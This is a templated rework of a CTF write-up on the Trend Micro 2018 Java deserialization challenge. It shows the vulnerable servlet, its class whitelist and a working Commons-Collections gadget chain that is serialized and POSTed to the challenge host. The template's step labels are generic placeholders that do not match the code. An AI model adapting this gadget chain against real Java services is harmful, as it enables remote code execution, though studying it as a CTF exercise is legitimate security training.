# Java pwn (misc, 300p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5C5C79827262FD0`
> Repository: p4-team/ctf
> Original path: 2018-09-15-trendmicro/misc_deserializer/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-15-trendmicro/misc_deserializer/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018 09 15 Trendmicro
**Difficulty:** 

## Description

Public 2018 09 15 trendmicro write-up for Java pwn (misc, 300p).

## Concept

Public 2018 09 15 trendmicro write-up for Java pwn (misc, 300p).

## Objective

Reproduce the documented solution for Java pwn (misc, 300p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
@WebServlet({"/jail"})
public class Server extends HttpServlet {
    private static final long serialVersionUID = 1L;

    public Server() {
    }

    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        try {
            ServletInputStream is = request.getInputStream();
            ObjectInputStream ois = new CustomOIS(is);
            Person person = (Person)ois.readObject();
            ois.close();
            response.getWriter().append("Sorry " + person.name + ". I cannot let you have the Flag!.");
        } catch (Exception var6) {
            response.setStatus(500);
            var6.printStackTrace(response.getWriter());
        }

    }
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
public class CustomOIS extends ObjectInputStream {
    private static final String[] whitelist = new String[]{"javax.management.BadAttributeValueExpException", "java.lang.Exception", "java.lang.Throwable", "[Ljava.lang.StackTraceElement;", "java.lang.StackTraceElement", "java.util.Collections$UnmodifiableList", "java.util.Collections$UnmodifiableCollection", "java.util.ArrayList", "org.apache.commons.collections.keyvalue.TiedMapEntry", "org.apache.commons.collections.map.LazyMap", "org.apache.commons.collections.functors.ChainedTransformer", "[Lorg.apache.commons.collections.Transformer;", "org.apache.commons.collections.functors.ConstantTransformer", "com.trendmicro.jail.Flag", "org.apache.commons.collections.functors.InvokerTransformer", "[Ljava.lang.Object;", "[Ljava.lang.Class;", "java.lang.String", "java.lang.Object", "java.lang.Integer", "java.lang.Number", "java.util.HashMap", "com.trendmicro.Person"};

    public CustomOIS(ServletInputStream is) throws IOException {
        super(is);
    }

    public Class resolveClass(ObjectStreamClass des) throws IOException, ClassNotFoundException {
        if (!Arrays.asList(whitelist).contains(des.getName())) {
            throw new ClassNotFoundException("Cannot deserialize " + des.getName());
        } else {
            return super.resolveClass(des);
        }
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
public class Flag implements Serializable {
    static final long serialVersionUID = 6119813099625710381L;

    public Flag() {
    }

    public static void getFlag() throws Exception {
        throw new Exception("");
    }
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```java
private static Object preparePayload() {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Flag.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getFlag", new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new ConstantTransformer(1)};
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        innerMap.put("foo", "foo");
        Map lazyMap = LazyMap.decorate(innerMap, transformerChain);
        TiedMapEntry entry = new TiedMapEntry(lazyMap, "foo");

        Object[] nodesArray = Whitebox.getInternalState(innerMap, "table");
        Object node = Arrays.stream(nodesArray)
                .filter(Objects::nonNull)
                .findFirst()
                .orElseThrow(() -> new RuntimeException("this can't happen"));
        Whitebox.setInternalState(node, "key", entry);
        return innerMap;
    }
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```java
public static void main(String[] args) throws IOException {
        RestTemplate restTemplate = new RestTemplate();
        Object payload = preparePayload();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try {
            ObjectOutput out = new ObjectOutputStream(bos);
            out.writeObject(payload);
            out.flush();
            byte[] yourBytes = bos.toByteArray();
            HttpEntity entity = new HttpEntity<>(yourBytes);
            ResponseEntity response = restTemplate.postForEntity("http://theflagmarshal.us-east-1.elasticbeanstalk.com/jail", entity, String.class);
            System.out.println(response);
            System.out.println(response.getStatusCode());
            System.out.println(response.getBody());
        } catch (HttpServerErrorException ex) {
            System.out.println(ex.getResponseBodyAsString());
        } finally {
            try {
                bos.close();
            } catch (IOException ex) {
                // ignore close exception
            }
        }
    }
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-09-15-trendmicro/misc_deserializer/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-15-trendmicro/misc_deserializer/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
